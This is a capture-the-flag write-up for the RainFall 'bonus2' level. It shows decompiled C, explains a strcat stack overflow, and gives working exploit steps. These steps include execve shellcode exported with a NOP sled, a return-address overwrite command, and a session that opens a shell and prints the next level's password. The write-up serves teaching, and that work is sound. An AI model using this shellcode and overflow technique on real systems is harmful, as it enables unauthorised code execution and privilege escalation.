### Source code (decompiled)

```c
int32_t greetuser()
{
    uint32_t language_1 = language;
    int32_t str;

    if (language_1 == 1)
        __builtin_memcpy(&str,
            "\x48\x79\x76\xc3\xa4\xc3\xa4\x20\x70\xc3\xa4\x69\x76\xc3\xa4\xc3\xa4\x20\x00", 0x13);
    else if (language_1 == 2)
        __builtin_strcpy(&str, "Goedemiddag! ");
    else if (!language_1)
        __builtin_strncpy(&str, "Hello ", 7);

    void arg_4;
    strcat(&str, &arg_4);
    return puts(&str);
}

int32_t main(int32_t argc, char** argv, char** envp)
{
    if (argc != 3)
        return 1;

    void var_60;
    __builtin_memset(&var_60, 0, 0x4c);
    size_t var_a8_1 = 0x28;
    char* var_ac = argv[1];
    char* name = &var_60;
    strncpy(name, var_ac, var_a8_1);
    size_t var_a8_2 = 0x20;
    var_ac = argv[2];
    void var_38;
    name = &var_38;
    strncpy(name, var_ac, var_a8_2);
    name = "LANG";
    char* name_1 = getenv(name);

    if (name_1)
    {
        size_t var_a8_3 = 2;
        var_ac = &data_804873d;
        name = name_1;

        if (memcmp(name, var_ac, var_a8_3))
        {
            size_t var_a8_4 = 2;
            var_ac = &data_8048740;
            name = name_1;

            if (!memcmp(name, var_ac, var_a8_4))
                language = 2;
        }
        else
            language = 1;
    }

    __builtin_memcpy(&name, &var_60, 0x4c);
    return greetuser();
}
```

### 1. Vulnerability analysis

The `bonus2` challenge is a **buffer overflow** triggered by `strcat` in `greetuser()` after “safe” `strncpy` usage in `main()`. It also uses the **`LANG` environment variable** to choose a greeting and to host shellcode.

**`main`:**

- Copies up to **40 bytes** from `argv[1]` into a buffer (`var_60`).
- Copies up to **32 bytes** from `argv[2]` into the buffer that follows (`var_38`).
- Reads `getenv("LANG")`. If it starts with `"fi"`, sets `language = 1` (Finnish). If `"nl"`, sets `language = 2` (Dutch). Otherwise the default greeting is used.
- Copies the combined 72 bytes (`0x4c`) into a buffer and calls `greetuser()`.

**`greetuser`:**

- Fills a local stack buffer `str` (72 bytes) with a greeting that depends on `language`:
  - Finnish: 18 bytes (`"Hyvää päivää "`).
  - Dutch: 13 bytes (`"Goedemiddag! "`).
  - Default: 6 bytes (`"Hello "`).
- Calls **`strcat(&str, name)`** where `name` is the 72-byte combined input from `main`.

**The flaw:** `main` limits input with `strncpy`, but `greetuser` uses `strcat` without checking that greeting + name fits in the 72-byte buffer. So we can overflow past the end of `str` and overwrite the saved return address.

### 2. Exploit strategy

We use the **Finnish** greeting (`LANG=fi`) because it is **18 bytes** long, giving the most room to control how many bytes we need in `argv[2]` before hitting the return address.

**Stack layout in `greetuser`:**

- Local buffer `str`: at `ebp - 0x48` → **72 bytes**.
- Saved EBP: 4 bytes.
- Saved return address (EIP): 4 bytes at `ebp + 4`.

So the distance from the start of `str` to the saved EIP is:

```text
72 + 4 = 76 bytes
```

**Filling the buffer:**

- Finnish greeting: **18 bytes**.
- `argv[1]`: **40 bytes** (max from `strncpy`).
- From `argv[2]` we need: `76 - 18 - 40 = 18` bytes of padding, then **4 bytes** to overwrite the return address with the address of our shellcode (e.g. in the environment).

**Shellcode:** We put a NOP sled and shellcode in an environment variable (e.g. `SHELLCODE`), then in GDB we find an address inside that region. Because the stack shifts outside GDB, we aim for the middle of the sled (e.g. `0xbffff8a0`).

### 3. Execution steps

**Step 1: Environment setup**

Export a NOP sled and shellcode, and set `LANG=fi`:

```bash
export SHELLCODE=$(python -c 'print "\x90"*2000 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80"')
export LANG=fi
```

**Step 2: Find the shellcode address**

In GDB, run the program once with these exports, then inspect the environment to find your `SHELLCODE` (e.g. `x/100s 0xbffff800` or use `getenv`). A typical target is somewhere in the middle of the NOPs, e.g. `0xbffff8a0`. Adjust for your environment; the stack may differ outside GDB.

**Step 3: Run the exploit**

- `argv[1]`: 40 bytes (e.g. `"A"*40`).
- `argv[2]`: 18 bytes padding + 4-byte return address (little endian), e.g. `0xbffff8a0` → `\xa0\xf8\xff\xbf`.

```bash
./bonus2 $(python -c 'print "A"*40') $(python -c 'print "B"*18 + "\xa0\xf8\xff\xbf"')
```

### 4. Why it works

- `strcat` in `greetuser` builds: **18** (greeting) + **40** (`argv[1]`) + **18** (`argv[2]` padding) = **76 bytes** in `str`.
- The next 4 bytes from `argv[2]` overwrite the **saved return address** of `greetuser`.
- When `greetuser` returns, execution jumps to the chosen address (e.g. `0xbffff8a0`), hits the NOP sled, and runs the shellcode, spawning a shell.

### 5. Example session

```bash
bonus2@RainFall:~$ export LANG=fi
bonus2@RainFall:~$ ./bonus2 $(python -c 'print "A"*40') $(python -c 'print "B"*18 + "\x80\xf8\xff\xbf"')
Hyvää päivää AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAABBBBBBBBBBBBBBBBBB????
$ whoami
bonus3
$ cat /home/user/bonus3/.pass
71d449df0f960b36e0055eb58c14d0f5d0ddc0b35328d657f91cf0df15910587
```

The exact return address (`0xbffff8a0`, `0xbffff880`, etc.) may need to be tuned on your system; use GDB to find the NOP/shellcode region and pick a stable address in the middle.
